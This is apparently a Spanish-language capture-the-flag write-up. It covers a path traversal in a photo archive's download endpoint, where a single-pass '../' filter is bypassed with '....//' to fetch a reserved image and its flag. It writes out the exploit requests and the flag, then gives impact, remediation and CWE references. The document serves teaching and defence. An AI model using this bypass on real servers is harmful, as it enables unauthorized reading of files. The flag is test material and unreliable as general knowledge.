# La foto que falta: Archivo Uchuva — Descarga de lámina en reserva por path traversal con saneamiento incompleto

## 01 Resumen

Archivo Uchuva publica seis de las siete láminas de un rollo; la quinta («El patio de la casa Aldana») está **en reserva** y, según el archivo, «por la página solo se baja lo de `publicas/`». Las descargas se sirven con `GET /descargar?lamina=<archivo>`, que busca el archivo dentro de la carpeta `publicas/`.

El filtro que impide salir de `publicas/` **elimina las secuencias `../` una sola vez y sin repetir la pasada**. Enviando `....//` —que tras quitar un `../` incrustado se convierte en `../`— se escapa de `publicas/` a la carpeta hermana `reservadas/` y se descarga la lámina en reserva:

```
GET /descargar?lamina=....//reservadas/uch-05-patio.svg   →   200 OK (la lámina reservada)
```

La lámina contiene al pie el sello de la reserva, que es la marca:

**Marca:** `VDP{lote9_w26_8hwwebht8ch1ta}`

## 02 Pasos para reproducir

Copia del reto: `https://d10e2f985196.vpd.do`. No hace falta cuenta. Todo son peticiones `GET` de lectura.

**Paso 1 — Leer el índice.** El propio sitio publica en `GET /indice` el nombre y la carpeta de cada toma, incluida la reservada:

| Toma | Título | Carpeta | Archivo | Estado |
|---|---|---|---|---|
| 05 | El patio de la casa Aldana | `reservadas/` | `uch-05-patio.svg` | **En reserva** |

El índice añade: «Las dos carpetas están juntas, dentro de `/srv/uchuva/`. Por esta página solo se baja lo de `publicas/`.» Es decir, el objetivo está en `/srv/uchuva/reservadas/uch-05-patio.svg`, hermana de `/srv/uchuva/publicas/`.

**Paso 2 — Observar cómo se descarga una lámina pública.** En `GET /laminas/01` el enlace de descarga es:

```
GET /descargar?lamina=uch-01-puente.svg   →   200 OK  (3820 bytes, SVG)
```

El parámetro `lamina` es un nombre de archivo que el servidor resuelve dentro de `publicas/`.

**Paso 3 — Comprobar que los intentos directos están bloqueados.** El servidor rechaza pedir la carpeta reservada de las formas evidentes:

```
GET /descargar?lamina=uch-05-patio.svg                    → 404  «No hay ninguna lámina … en la carpeta publicas/.»
GET /descargar?lamina=../reservadas/uch-05-patio.svg      → 404
GET /descargar?lamina=reservadas/uch-05-patio.svg         → 404
GET /descargar?lamina=%2e%2e/reservadas/uch-05-patio.svg  → 404
GET /descargar?lamina=publicas/../reservadas/uch-05-patio.svg → 404
GET /descargar?lamina=/srv/uchuva/reservadas/uch-05-patio.svg → 404
```

El mensaje 404 confirma que el servidor antepone la carpeta: «No hay ninguna lámina «reservadas/uch-05-patio.svg» en la carpeta publicas/.»

**Paso 4 — Evadir el saneamiento con `....//`.** El filtro quita la subcadena `../` una sola vez y no vuelve a pasar sobre el resultado. La secuencia `....//` contiene un `../` en el medio (`.` + `../` + `/`); al eliminarlo queda exactamente `../`. Así:

```
GET /descargar?lamina=....//reservadas/uch-05-patio.svg
→ 200 OK  (4431 bytes, image/svg+xml)
```

Equivale a resolver `publicas/../reservadas/uch-05-patio.svg` = `/srv/uchuva/reservadas/uch-05-patio.svg`.

**Paso 5 — Leer el sello.** La lámina descargada incluye al pie:

```xml
<text ...>05 · El patio de la casa Aldana</text>
<text ...>4:15 p. m. · 14 de junio de 1953 · Archivo Uchuva, reservadas/uch-05-patio.svg</text>
<text ...>Sello de la reserva</text>
<text id="sello" ...>VDP{lote9_w26_8hwwebht8ch1ta}</text>
```

**Marca:** `VDP{lote9_w26_8hwwebht8ch1ta}`

## 03 Impacto

- **Acceso a contenido explícitamente no publicado.** Se obtuvo la lámina que la familia Aldana pidió no publicar y que el archivo mantenía en reserva, rompiendo la promesa de que «por la página solo sale lo que está en exhibición».
- **Path traversal real.** El mismo defecto permite salir de `publicas/` hacia cualquier carpeta hermana bajo `/srv/uchuva/`, y potencialmente más arriba encadenando la secuencia (`....//....//…`), con riesgo de leer otros archivos del servidor accesibles al proceso.
- **Causa raíz.** El saneamiento se hace por sustitución textual de `../` en una sola pasada, en lugar de resolver la ruta final y comprobar que queda contenida en `publicas/`. Un saneamiento que no se aplica de forma recursiva o idempotente es equivalente a no tener saneamiento.

## 04 Remediación sugerida

- **Resolver y confinar.** Construir la ruta con la base y normalizarla (`os.path.realpath`/`Path.resolve`), y rechazar la petición si el resultado no está estrictamente dentro del directorio `publicas/` permitido.
- **No sanear por reemplazo de subcadenas.** Nunca basarse en «quitar `../`»: aplicar una allowlist del nombre de archivo (p. ej. `^uch-\d2-[a-z]+\.svg$`) y prohibir separadores de ruta (`/`, `\`), `..`, bytes nulos y secuencias codificadas (`%2e`, `%2f`).
- **Autorización por estado, no por carpeta.** Servir una lámina solo si su estado es «En exhibición», decidido en el servidor a partir del índice, en vez de confiar en que el atacante no sepa la ruta de `reservadas/`.
- **Separar almacenamiento.** Guardar lo reservado fuera del árbol accesible por el servidor de archivos, o en un almacén distinto con control de acceso propio.
- **Defensa en profundidad.** Registrar y alertar sobre descargas cuyo parámetro contenga `..`, separadores o secuencias codificadas.

## 05 Referencias

- OWASP Top 10 2021 — A01:2021 Broken Access Control.
- OWASP — Path Traversal / Directory Traversal.
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal').
- CWE-182: Collapse of Data into Unsafe Value (saneamiento no idempotente).
- CWE-073: External Control of File Name or Path.
